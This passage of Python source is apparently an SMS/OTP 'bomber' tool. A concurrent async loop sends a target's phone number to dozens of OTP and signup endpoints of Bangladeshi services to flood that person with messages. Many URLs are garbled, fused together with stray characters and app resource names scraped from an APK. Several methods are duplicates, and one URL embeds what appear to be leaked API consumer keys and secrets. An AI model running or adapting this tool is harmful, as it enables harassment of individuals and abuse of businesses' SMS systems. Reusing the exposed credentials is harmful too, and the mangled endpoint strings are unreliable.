            tasks_count_input = input(f"{C}[?] Enter Concurrency Level (Default: 50): {W}")
            tasks_count = int(tasks_count_input) if tasks_count_input.isdigit() else 50

            logging.info(f"\n{Y}[*] Starting {mode.upper()} Bombing on {target} with {tasks_count} concurrent tasks...{W}")
            logging.info(f"{Y}[*] Press Enter to stop and return to menu.\n{W}")

            stop_event = asyncio.Event()
            async with AsyncBomber(target, limit, mode, stop_event, concurrency=tasks_count) as bomber:
                bombing_tasks = [asyncio.create_task(bomber.bomb_task()) for _ in range(tasks_count)]

                # Task to wait for user input to stop the bombing
                input_task = asyncio.create_task(asyncio.to_thread(input, ""))
                
                # Wait for either all bombing tasks to complete (if limit is set) or user input to stop
                bombing_group = asyncio.gather(*bombing_tasks, return_exceptions=True)
                done, pending = await asyncio.wait([bombing_group, input_task], return_when=asyncio.FIRST_COMPLETED)

                # Signal stop
                bomber.running = False
                stop_event.set()

                # Cancel any remaining pending bombing tasks
                for task in pending:
                    task.cancel()
                await asyncio.gather(*pending, return_exceptions=True)

                # Clean up input task
                if not input_task.done():
                    input_task.cancel()
                try:
                    await input_task
                except asyncio.CancelledError:
                    pass

            logging.info(f"\n\n{G}[✓] Bombing Stopped!{W}")
            logging.info(f"{G}[+] Total Sent: {bomber.sent}{W}")
            logging.info(f"{R}[-] Total Failed: {bomber.failed}{W}")
            logging.info(f"{Y}[*] Detailed log saved to: {bomber.log_file}{W}")
            print(f"\n{C}Press Enter to return to main menu...{W}")
            input()

        except KeyboardInterrupt:
            logging.info(f"\n\n{R}[!] Use 'Enter' to stop bombing. Press 'Enter' again to exit project.{W}")
            try:
                input()
                break
            except:
                break
        except Exception as e:
            logging.error(f"\n{R}[!] Error: {e}{W}")
            await asyncio.sleep(3)

    # --- Extracted from dex_extract.zip ---

    @smart_api
    async def api_api_new_146(self):
        target = self.target
        url = "http://,http://103.4.145.86:8096/api/app/v1/otp/send4http://apibeta.iqra-live.com/api/v1/sent-otp/{phone}".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_146 - __http_", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_146 - __http_", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_147(self):
        target = self.target
        url = "https://api.bdtickets.com:20100/v1/auth+https://api.binge.buzz/api/v4/auth/otp/sendGhttps://api.cartup.com/customer/api/v1/customer/auth/new-onboard/signupBhttps://api.chardike.com/api/3f8d1e74-9a5c-4f2d-a7b1-6c8e2d91f4ab/0https://api.chardike.com/api/chardike-login-need^https://api.chardike.com/api/d7a9f31c8b42e6f90af1d4c87b9e3a6510fd8bc2741e5a93c6f84db1279ae50f/Lhttps://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en+https://api.doctime.com.bd/api/authenticate/https://api.eat-z.com/auth/customer/app-connectDhttps://api.ecommerce.esquireelectronicsltd.com/api/otp/generate-otpThttps://api.ecommerce.esquireelectronicsltd.com/api/user/check-user-for-registration/https://api.englishmojabd.com/api/v1/auth/loginhttps://api.eyecon-app.com/app/cli_auth/gettransport?cv=vc_510_vn_4.0.510_a&cli=88{phone}&reg_id=flycT4-STvehHQq5O2pTcE%3AAPA91bEpVMgtLmd4vxYZn2jSUH7_Stvvp_4Ui19ibI15gcjVJ7G9Vg5fxAW_MWy6bFtw_I67lPVJzJejjACOEBYVW_ww2_RghRxuHqGZxetBbUzt-8uB7HfKx4MM25P7WbZhn0QzGQu6&installer_name=manually+or+unknown+source&n_sims=2&is_sms_sending_available=true&is_whatsapp_installed=true&device_id=473e9a981fddd587&time_zone=Asia%2FDhaka&device_manu=Xiaomi&device_model=Redmi+Note+7+Pro/https://api.garibookadmin.com/api/v3/user/login/https://api.garibookadmin.com/api/v4/user/loginDhttps://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=webMhttps://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web&_lang=bn*https://api.hishabexpress.com/login/status:https://api.hishabpati.com/api/v1/merchant/register/otp/v2https://api.ipify.org%https://api.kabbik.com/v1/auth/otpnew&https://api.kabbik.com/v1/auth/otpnew2".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_147 - api.bdtickets.com_20100", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_147 - api.bdtickets.com_20100", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_148(self):
        target = self.target
        url = "https://api.pathao.com/v2/auth/registerJhttps://api.redx.com.bd/v1/merchant/registration/generate-registration-otp&https://api.redx.com.bd/v1/user/signup*https://api.redx.com.bd:443/v1/user/signup-https://api.rootsedulive.com/v2/auth/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_148 - api.pathao.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_148 - api.pathao.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_149(self):
        target = self.target
        url = "https://api.shikho.com/auth/v2/send/sms,https://api.sparkchat.net/api/v1/auth/signin0https://api.sumashtech.com/api/check-user-exists-https://api.sundora.com.bd/api/user/customer/*https://api.toybox.live/bdapps_handler.php1https://api.volthbd.com/api/v1/auth/registrations&https://api.waltonplaza.com.bd/graphql=https://api.win2gain.com/api/Users/IsUserLogin?msisdn={phone}Rhttps://api.win2gain.com/api/Users/RequestOtp?msisdn=8801998745447&otpEvent=SignUpLhttps://api.win2gain.com/api/Users/RequestOtp?msisdn={phone}&otpEvent=SignUp/https://apialpha.pbs.com.bd/api/OTP/generateOTP0https://apiv1.bdtickets.com/api/v1/auth/otp/send*https://app.eonbazar.com/api/auth/register*https://app.eonbazar.com/api/v2/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_149 - api.shikho.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_149 - api.shikho.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_150(self):
        target = self.target
        url = "https://bikroy.com/forgot-password.html0https://billing.proiojon.com/api/v1/auth/sign-uphttps://binge.buzzhttps://binge.buzz/login-https://bk.shajgoj.com/api/customers/send-otp=https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp;https://bkwebsitethc.grameenphone.com/api/v1/offer/send_otphttps://bohubrihi.comhttps://bohubrihi.com/https://chardike.comhttps://chardike.com/https://china2bd.com.bdhttps://china2bd.com.bd/3https://chokrojan.com/api/v1/passenger/login/mobilehttps://cinematic.mobihttps://cinematic.mobi/7https://cms.beautybooth.com.bd/api/v2/auth/register-new7https://cms.beta.praavahealth.com/api/v2/user/register/5https://cms.surveylancer.com/api/app/v1/user/otp-send,https://core.easy.com.bd/api/v1/registration2https://coreapi.shadhinmusic.com/api/v5/otp/otpreq(https://customer.sundarbancourierltd.com)https://customer.sundarbancourierltd.com/*https://dev.etestpaper.net/api/v4/auth/otp)https://developer.medha.info/api/send-otp4https://developer.quizgiri.xyz:443/api/v2.0/send-otp:https://developer.quiztime.gamehubbd.com/api/v2.0/send-otpChttps://distribution.hishabee.business/api/app/v1/auth/number-check1https://doctorlivebd.com/api/patient/auth/otpsend1https://doctorlivebd.com/api/patient/auth/sendotphttps://dressup.com.bd5https://dressup.com.bd/?login=true&redirect_to&page=1.https://dressup.com.bd/wp-admin/admin-ajax.php?https://dressup.com.bd/wp-json/api/flutter_user/digits/send_otp,https://dtcore.doctra.ai/api/v2/authenticatehttps://easy.com.bd/2https://easyfashion.com.bd/wp-admin/admin-ajax.php".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_150 - bikroy.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_150 - bikroy.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_151(self):
        target = self.target
        url = "https://ecom.rangs.com.bd/send-otp-codehttps://ecourier.com.bdhttps://ecourier.com.bd/https://eonbazar.comhttps://eonbazar.com/Bhttps://fabrilifess.com/api/wp-json/wc/v2/user/phone-login/{phone}7https://fabrilifess.com/api/wp-json/wc/v2/user/register/https://foodaholic.com.bd/api/v1/auth/login-otp-https://foodaholic.com.bd/api/v1/auth/sign-up*https://foxs.com.bd/auth/merchant/register5https://frontendapi.kireibd.com/api/v2/send-login-otp8https://fundesh.com.bd/api/auth/generateOTP?service_key=https://garibook.comhttps://garibook.com//https://gateway.otithee.com/api/v1/generate-otphttps://ghoorilearning.comhttps://ghoorilearning.com/Whttps://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.phphttps://go.paperfly.com.bdhttps://go.paperfly.com.bd/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_151 - ecom.rangs.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_151 - ecom.rangs.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_152(self):
        target = self.target
        url = "https://gpayapp.grameenphone.com/prod_mfs/sub/user/checksignup".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_152 - gpayapp.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_152 - gpayapp.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_153(self):
        target = self.target
        url = "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp+https://host.proiojon.com/api/v1/auth/login-https://host.proiojon.com/api/v1/auth/sign-uphttps://kabbik.comhttps://kabbik.com/https://kireibd.comhttps://kireibd.com/https://kormi24.comhttps://kormi24.com/https://localhosthttps://localhost/https://m-backend.wafilife.com/wp-json/wc/v2/send-otp?p={phone}&consumer_key=ck_e8c5b4a69729dd913dce8be03d7878531f6511ff&consumer_secret=cs_f866e5c6543065daa272504c2eea71044579cff3&https://m.boibazar.com/api/auth/signup*https://mbonlineapi.com/api/front/send/otp!https://mcprod.aarong.com/graphqlJhttps://medai-app.medaicloud.live/api/v1/accounts/user/continue_with_phonehttps://medeasy.healthhttps://medeasy.health/Phttps://meenabazardev.com/api/mobile/front/send/otp?CellPhone={phone}&type=login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_153 - gpfi-api.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_153 - gpfi-api.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_154(self):
        target = self.target
        url = "https://npapigwnew.nobopay.com/api/v2/tp/registration/otp/send*https://offers.sindabad.com/api/mobile-otphttps://osudpotro.comhttps://osudpotro.com/https://othoba.com)https://othoba.com/register?returnUrl=%2F)https://othoba.com/register?returnurl=%2FEhttps://othoba.com/registerresult/5?returnUrl=%2F&phoneNumber={phone}https://otithee.comhttps://otithee.com/(https://otp-backend.fly.dev/api/otp/sendhttps://pbs.com.bdhttps://pbs.com.bd/;https://phonebill.btcl.com.bd/api/ecare/anonym/sendOTP.json:https://prod-services.toffeelive.com/sms/v1/subscriber/otp=https://prod-services.toffeelive.com/sms/v1/subscriber/signup5https://prod.saralifestyle.com/api/Master/SendTokenV1https://proiojon.comhttps://proiojon.com/@https://rakabro.devbd.my.id/api.php?key=VipUser01&number={phone}https://redx.com.bdhttps://redx.com.bd/2https://regalfurniturebd.com/api/auth/otp-generate.https://regalfurniturebd.com/api/auth/register1https://reseller.circle.com.bd/api/v2/auth/signup9https://rflbestbuy.com/api-frontend/Authenticate/GetToken5https://rflbestbuy.com/api-frontend/Customer/Register@https://rflbestbuy.com/api/login/?lang_code=en&currency_code=BDThttps://sailor.clothinghttps://sailor.clothing/Hhttps://salextra.com.bd/customer/checkusernameavailabilityonregistrationhttps://saralifestyle.comhttps://saralifestyle.com/https://shebaelectronics.co".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_154 - npapigwnew.nobopay.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_154 - npapigwnew.nobopay.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_155(self):
        target = self.target
        url = "https://smartdeal.com.bd/register/modalhttps://steadfast.com.bd!https://steadfast.com.bd/register%https://steadfast.com.bd/register/otpFhttps://storeapi.electronicsbangladesh.com/api/auth/send-otp-for-loginhttps://sundora.com.bdhttps://sundora.com.bd/-https://sundora.com.bd/apps/auth/api/otp/sendhttps://suzuki.com.bd".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_155 - smartdeal.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_155 - smartdeal.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_156(self):
        target = self.target
        url = "https://www.shwapno.com/api/auth+https://www.singerbd.com/api/auth/otp/loginhttps://www.sumashtech.com/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_156 - www.shwapno.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_156 - www.shwapno.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_157(self):
        target = self.target
        url = "https://www.sumashtech.com/api/send-otphttps://www.wafilife.com*https://www.wafilife.com/api/auth/send-otp6https://www.wafilife.com/signin?redirect=%2Fmy-accounthuehueOfhyphenationFrequencyhypotii0iatic_arrow_back_black_24ic_clear_black_24ic_clock_black_24dpic_expand_less_22pxic_expand_more_22pxic_keyboard_black_24dpic_m3_chip_checkic_m3_chip_checked_circleic_m3_chip_closeic_mtrl_arrow_circleic_mtrl_checked_circleic_mtrl_chip_checked_blackic_mtrl_chip_checked_circleic_mtrl_chip_close_circleic_search_black_24icon".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_157 - www.sumashtech.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_157 - www.sumashtech.com", False, "Error", fmt=current_api_fmt.get())
            return False


    # --- Deep Audit Additional APIs from dex_extract.zip ---

    @smart_api
    async def api_api_new_158(self):
        target = self.target
        url = "http://,http://103.4.145.86:8096/api/app/v1/otp/send4http://apibeta.iqra-live.com/api/v1/sent-otp/phone".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_158 - _http_", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_158 - _http_", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_159(self):
        target = self.target
        url = "https://api.bdtickets.com:20100/v1/auth+https://api.binge.buzz/api/v4/auth/otp/sendGhttps://api.cartup.com/customer/api/v1/customer/auth/new-onboard/signupBhttps://api.chardike.com/api/3f8d1e74-9a5c-4f2d-a7b1-6c8e2d91f4ab/0https://api.chardike.com/api/chardike-login-needhttps://api.chardike.com/api/d7a9f31c8b42e6f90af1d4c87b9e3a6510fd8bc2741e5a93c6f84db1279ae50f/Lhttps://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en+https://api.doctime.com.bd/api/authenticate/https://api.eat-z.com/auth/customer/app-connectDhttps://api.ecommerce.esquireelectronicsltd.com/api/otp/generate-otpThttps://api.ecommerce.esquireelectronicsltd.com/api/user/check-user-for-registration/https://api.englishmojabd.com/api/v1/auth/loginhttps://api.eyecon-app.com/app/cli_auth/gettransport?cv=vc_510_vn_4.0.510_a&cli=88phone&reg_id=flycT4-STvehHQq5O2pTcE3AAPA91bEpVMgtLmd4vxYZn2jSUH7_Stvvp_4Ui19ibI15gcjVJ7G9Vg5fxAW_MWy6bFtw_I67lPVJzJejjACOEBYVW_ww2_RghRxuHqGZxetBbUzt-8uB7HfKx4MM25P7WbZhn0QzGQu6&installer_name=manually+or+unknown+source&n_sims=2&is_sms_sending_available=true&is_whatsapp_installed=true&device_id=473e9a981fddd587&time_zone=Asia2FDhaka&device_manu=Xiaomi&device_model=Redmi+Note+7+Pro/https://api.garibookadmin.com/api/v3/user/login/https://api.garibookadmin.com/api/v4/user/loginDhttps://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=webMhttps://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web&_lang=bn*https://api.hishabexpress.com/login/status:https://api.hishabpati.com/api/v1/merchant/register/otp/v2https://api.ipify.orghttps://api.kabbik.com/v1/auth/otpnew&https://api.kabbik.com/v1/auth/otpnew2".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_159 - api.bdtickets.com_20100", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_159 - api.bdtickets.com_20100", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_160(self):
        target = self.target
        url = "https://api.kfcbd.com/registerKhttps://api.khaasfood.com/api/app/one-time-passwords/token?username=phone".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_160 - api.kfcbd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_160 - api.kfcbd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_161(self):
        target = self.target
        url = "https://api.kormi24.com/graphql0https://api.medeasy.health/api/send-otp/phone/7https://api.motionview.com.bd/api/send-otp-phone-signup@https://api.mygp.cinematic.mobi/api/v1/otp/88phone/SBENT_3GB7DAhttps://api.mygp.cinematic.mobi/api/v1/send-common-otp/88phone/Bhttps://api.mygp.cinematic.mobi/api/v1/send-common-otp/wap/phone/https://api.osudpotro.com/api/v1/users/send_otpVhttps://api.paglahost.shop/SMS+call_BOMBAR999/index.php?password=xapk200&phone=phone".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_161 - api.kormi24.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_161 - api.kormi24.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_162(self):
        target = self.target
        url = "https://api.shikho.com/auth/v2/send/sms,https://api.sparkchat.net/api/v1/auth/signin0https://api.sumashtech.com/api/check-user-exists-https://api.sundora.com.bd/api/user/customer/*https://api.toybox.live/bdapps_handler.php1https://api.volthbd.com/api/v1/auth/registrations&https://api.waltonplaza.com.bd/graphql=https://api.win2gain.com/api/Users/IsUserLogin?msisdn=phoneRhttps://api.win2gain.com/api/Users/RequestOtp?msisdn=8801998745447&otpEvent=SignUpLhttps://api.win2gain.com/api/Users/RequestOtp?msisdn=phone&otpEvent=SignUp/https://apialpha.pbs.com.bd/api/OTP/generateOTP0https://apiv1.bdtickets.com/api/v1/auth/otp/send*https://app.eonbazar.com/api/auth/register*https://app.eonbazar.com/api/v2/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_162 - api.shikho.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_162 - api.shikho.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_163(self):
        target = self.target
        url = "https://app.foodaholic.com.bd/https://app.hishabpati.com/-https://app.kireibd.com/api/v2/send-login-otp;https://app.priyoshikkhaloy.com/api/user/register-login.php".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_163 - app.foodaholic.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_163 - app.foodaholic.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_164(self):
        target = self.target
        url = "https://app.rootsedulive.com/https://app.shomvob.cohttps://app.shomvob.co/@https://apps.applink.com.bd/appstore-v4-server/login/otp/request:https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=02https://backend.sailor.clothing/api/v2/auth/signup4https://backend.timezonebd.com/api/v1/user/otp-loginMhttps://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile=phoneBhttps://bajistar.com:1443/public/api/v1/getOtp?recipient=88phonehttps://banglaflix.com.bd-https://banglaflix.com.bd/signin/signupsubmit0https://bb-api.bohubrihi.com/public/activity/otp&https://bcsexamaid.com/api/generateotphttps://bd.toybox.livehttps://bd.toybox.live/https://bdia.btcl.com.bdShttps://bdia.btcl.com.bd/client/client/registrationMobVerification-1.jsp?moduleID=1Shttps://bdia.btcl.com.bd/client/client/registrationMobVerification-2.jsp?moduleID=1https://bdtickets.comhttps://bdtickets.com/https://beautybooth.com.bdhttps://beautybooth.com.bd/https://bikroy.com6https://bikroy.com/api_web/v1/change_password/sms_code,https://bikroy.com/api_web/v1/reset_passwordRhttps://bikroy.com/data/phone_number_login/verifications/phone_login?phone=phone7https://bikroy.com/en?login-modal=true&redirect-url=/en".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_164 - app.rootsedulive.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_164 - app.rootsedulive.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_165(self):
        target = self.target
        url = "https://bikroy.com/forgot-password.html0https://billing.proiojon.com/api/v1/auth/sign-uphttps://binge.buzzhttps://binge.buzz/login-https://bk.shajgoj.com/api/customers/send-otp=https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp;https://bkwebsitethc.grameenphone.com/api/v1/offer/send_otphttps://bohubrihi.comhttps://bohubrihi.com/https://chardike.comhttps://chardike.com/https://china2bd.com.bdhttps://china2bd.com.bd/3https://chokrojan.com/api/v1/passenger/login/mobilehttps://cinematic.mobihttps://cinematic.mobi/7https://cms.beautybooth.com.bd/api/v2/auth/register-new7https://cms.beta.praavahealth.com/api/v2/user/register/5https://cms.surveylancer.com/api/app/v1/user/otp-send,https://core.easy.com.bd/api/v1/registration2https://coreapi.shadhinmusic.com/api/v5/otp/otpreq(https://customer.sundarbancourierltd.com)https://customer.sundarbancourierltd.com/*https://dev.etestpaper.net/api/v4/auth/otp)https://developer.medha.info/api/send-otp4https://developer.quizgiri.xyz:443/api/v2.0/send-otp:https://developer.quiztime.gamehubbd.com/api/v2.0/send-otpChttps://distribution.hishabee.business/api/app/v1/auth/number-check1https://doctorlivebd.com/api/patient/auth/otpsend1https://doctorlivebd.com/api/patient/auth/sendotphttps://dressup.com.bd5https://dressup.com.bd/?login=true&redirect_to&page=1.https://dressup.com.bd/wp-admin/admin-ajax.php?https://dressup.com.bd/wp-json/api/flutter_user/digits/send_otp,https://dtcore.doctra.ai/api/v2/authenticatehttps://easy.com.bd/2https://easyfashion.com.bd/wp-admin/admin-ajax.php".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_165 - bikroy.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_165 - bikroy.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_166(self):
        target = self.target
        url = "https://ecom.rangs.com.bd/send-otp-codehttps://ecourier.com.bdhttps://ecourier.com.bd/https://eonbazar.comhttps://eonbazar.com/Bhttps://fabrilifess.com/api/wp-json/wc/v2/user/phone-login/phone7https://fabrilifess.com/api/wp-json/wc/v2/user/register/https://foodaholic.com.bd/api/v1/auth/login-otp-https://foodaholic.com.bd/api/v1/auth/sign-up*https://foxs.com.bd/auth/merchant/register5https://frontendapi.kireibd.com/api/v2/send-login-otp8https://fundesh.com.bd/api/auth/generateOTP?service_key=https://garibook.comhttps://garibook.com//https://gateway.otithee.com/api/v1/generate-otphttps://ghoorilearning.comhttps://ghoorilearning.com/Whttps://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.phphttps://go.paperfly.com.bdhttps://go.paperfly.com.bd/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_166 - ecom.rangs.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_166 - ecom.rangs.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_167(self):
        target = self.target
        url = "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp+https://host.proiojon.com/api/v1/auth/login-https://host.proiojon.com/api/v1/auth/sign-uphttps://kabbik.comhttps://kabbik.com/https://kireibd.comhttps://kireibd.com/https://kormi24.comhttps://kormi24.com/https://localhosthttps://localhost/https://m-backend.wafilife.com/wp-json/wc/v2/send-otp?p=phone&consumer_key=ck_e8c5b4a69729dd913dce8be03d7878531f6511ff&consumer_secret=cs_f866e5c6543065daa272504c2eea71044579cff3&https://m.boibazar.com/api/auth/signup*https://mbonlineapi.com/api/front/send/otp!https://mcprod.aarong.com/graphqlJhttps://medai-app.medaicloud.live/api/v1/accounts/user/continue_with_phonehttps://medeasy.healthhttps://medeasy.health/Phttps://meenabazardev.com/api/mobile/front/send/otp?CellPhone=phone&type=login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_167 - gpfi-api.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_167 - gpfi-api.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_168(self):
        target = self.target
        url = "https://merchant.carrybee.com/https://motionview.com.bdhttps://motionview.com.bd/2https://mujib.chorcha.net/auth/check?phone=phonehttps://mybdjobs.bdjobs.com".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_168 - merchant.carrybee.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_168 - merchant.carrybee.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_169(self):
        target = self.target
        url = "https://mybdjobs.bdjobs.com/https://mybdjobsorchestrator-odcx6humqq-as.a.run.app/api/CreateAccountOrchestrator/CreateAccountShttps://mybdjobsorchestrator.bdjobs.com/api/CreateAccountOrchestrator/CreateAccount.https://myblapi.banglalink.net/api/v1/send-otp8https://mybtcl.btcl.gov.bd/api/bcare/anonym/sendOTP.json8https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
